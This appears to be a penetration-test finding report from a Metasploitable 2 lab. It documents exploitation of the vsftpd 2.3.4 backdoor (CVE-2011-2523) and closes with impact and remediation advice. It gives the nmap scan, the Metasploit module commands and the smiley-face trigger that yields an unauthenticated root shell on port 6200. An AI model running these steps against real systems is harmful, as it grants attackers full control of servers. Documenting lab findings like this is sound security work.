# Title
Exploitation of Malicious Backdoor in vsftpd v2.3.4 (CVE-2011-2523)

# Risk Rating
CVSS v3: 9.8 Critical

# Summary
During the vulnerability assessment of the target system (Metasploitable 2), a critical security flaw was identified in the FTP service running on port 21. The system was running vsftpd version 2.3.4, which is known to contain a malicious backdoor. This vulnerability was successfully exploited using the Metasploit Framework, resulting in an unauthenticated, remote root command shell. This grants an attacker complete control over the compromised server.

# Background
In July 2011, the master repository for vsftpd (Very Secure FTP Daemon) was compromised, and a malicious backdoor was introduced into the v2.3.4 source code. If a user attempts to log into this specific version of the FTP server with a username ending in a smiley face `:)`, the backdoor triggers and opens a listening shell on port 6200, running with root privileges.

# Technical Details & Evidence
The following steps outline the methodology used to discover and exploit the vulnerability.

## 1.0 Reconnaissance
An initial port scan was conducted using Nmap to identify running services and their versions on the target IP (`<Target_IP>`).

```bash
nmap -sV -p 21 <Target_IP>
```
![nmap](assets/nmap.png)

The Nmap scan confirmed that the target is running the vulnerable vsftpd 2.3.4 service.

## 2.0 Vulnerability Identification
With the version identified, the Metasploit Framework was launched to search for applicable exploits.

```bash
msfconsole
msf > search vsftpd 2.3.4
```

![nmap](assets/search.png)

Metasploit identified the module: `exploit/unix/ftp/vsftpd_234_backdoor`.

## 3.0 Exploitation
The appropriate exploit module was selected and configured to target the vulnerable FTP server.

```bash
msf > use exploit/unix/ftp/vsftpd_234_backdoor
msf exploit(unix/ftp/vsftpd_234_backdoor) > set RHOSTS <Target_IP>
msf exploit(unix/ftp/vsftpd_234_backdoor) > exploit
```

![exploit](assets/exploit.png)

The exploit successfully triggered the backdoor, opening a command shell on port 6200.

## 4.0 Post-Exploitation & Privilege Verification
Verification commands were executed to confirm the access level obtained.

```bash
whoami
id
uname -a
```

![evidence](assets/evidence.png)

The evidence above confirms that a root-level shell was successfully established without requiring any authentication credentials.

# Impact

The exploitation of this vulnerability has a **Critical** impact. By simply sending a specifically crafted string to the FTP service, an unauthenticated attacker over the network can instantly gain root (administrative) access. This allows the attacker to steal sensitive data, pivot to other machines on the internal network, install ransomware, or completely destroy the system.

# Remediation Advice

### 1.0 Patch/Upgrade
Immediately upgrade the vsftpd service to a newer, secure version (`v3.0.0` or higher) that does not contain the malicious backdoor.

### 2.0 Service Review
If FTP is not required for business operations, disable the service entirely to reduce the attack surface.

### 3.0 Network Controls
Implement firewall rules to restrict FTP access (Port 21) only to trusted internal IP addresses, and block unauthorized outbound/inbound connections to unusual ports (such as port 6200).

# References
[NIST | CVE-2011-2523](https://nvd.nist.gov/vuln/detail/CVE-2011-2523)